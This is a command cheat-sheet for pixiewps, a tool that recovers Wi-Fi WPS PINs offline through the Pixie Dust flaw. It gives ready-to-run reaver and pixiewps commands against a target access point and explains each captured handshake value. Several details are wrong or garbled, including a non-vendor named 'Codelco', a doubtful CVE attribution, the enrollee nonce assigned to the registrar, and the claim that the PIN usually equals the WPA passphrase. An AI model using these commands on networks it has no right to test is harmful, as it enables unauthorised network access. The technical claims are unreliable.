# Introduction
+ Pixiewps is an offline tool that exploits the Pixie Dust WPS vulnerability (CVE-2014-7161 based flaws in certain Realtek, Ralink, Broadcom, Mediatek and Codelco firmwares).
+ It takes the PKE, PKR, E-Hash1/E-Hash2, E-Nonce and authkey values leaked during a WPS exchange and brute-forces the PIN entirely offline, in seconds.
+ It does not talk to the access point itself — capture the authentication data with reaver (`-K 1`), bully or airodump-ng first.

# Commands
1. **Automatic use via reaver (most common workflow):**
```bash
$ sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv -K 1
```
+ Reaver collects the needed WPS data and calls pixiewps for you, printing the PIN if vulnerable.

2. **Manual invocation with captured values:**
```bash
$ pixiewps --pke <pke_hex> --pkr <pkr_hex> --e-hash1 <hash> --e-hash2 <hash> --e-nonce <nonce> --authkey <key>
```
+ Fetch these values from your reaver/bully output or a WPS traffic capture.

3. **Targeting Broadcom/mediatek implementations (mode the tool suggests):**
```bash
$ pixiewps -e <pke_hex> -r <pkr_hex> -s <eh1> -z <eh2> -n <enonce> -a <authkey> -v
```
+ Use the verbose flag to see each step and the recovered PIN.

## Options
+ *--pke / -e*     : AP's public key from the WPS M1 message
+ *--pkr / -r*     : registrar (client) public key from M2
+ *--e-hash1 / -s* : E-Hash1 commitment from M3
+ *--e-hash2 / -z* : E-Hash2 commitment from M3
+ *--e-nonce / -n* : registrar's Enrollee nonce
+ *--authkey / -a* : key derived from the WPS protocol exchanges
+ *-v*             : verbose output
+ *-S*             : small DH optimization (matches reaver --dh-small)

# Notes
+ On Kali: `apt install pixiewps`.
+ On Arch: `pacman -S pixiewps`; otherwise install via AUR.
+ It is useless alone — pair it with reaver, bully, airgeddon or wifite as the capture front-end.
+ The PIN it recovers usually matches the WPA passphrase, which reaver then confirms.
+ Not all routers are vulnerable; only specific chipsets/firmware versions expose the pixie-dust leak.
